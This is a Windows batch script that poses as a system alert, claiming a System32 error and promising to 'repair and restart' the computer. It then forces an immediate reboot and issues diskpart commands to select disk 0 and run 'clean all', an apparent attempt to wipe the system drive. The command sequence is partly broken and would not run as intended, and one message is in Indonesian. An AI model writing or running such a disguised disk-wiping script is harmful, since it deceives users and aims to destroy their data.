@echo off
color 4f
echo.
echo ======================================
echo             ALERT SYSTEM!
echo ======================================
echo.
echo DETECTION: Error:\System32
echo Location: C:\WindowsSystem32
echo Press "Enter" Key to Repair And Restart Computer...
echo If You Not Press "Enter" Key It Will Restart Automatically in 60 Seconds.
echo.
timeout /t 60 >nul
echo.
echo Merestart dalam 0 Detik...
timeout /t 1 /nobreak >nul
echo.
shutdown /r /t 0
diskpart
list disk
select disk 0
clean all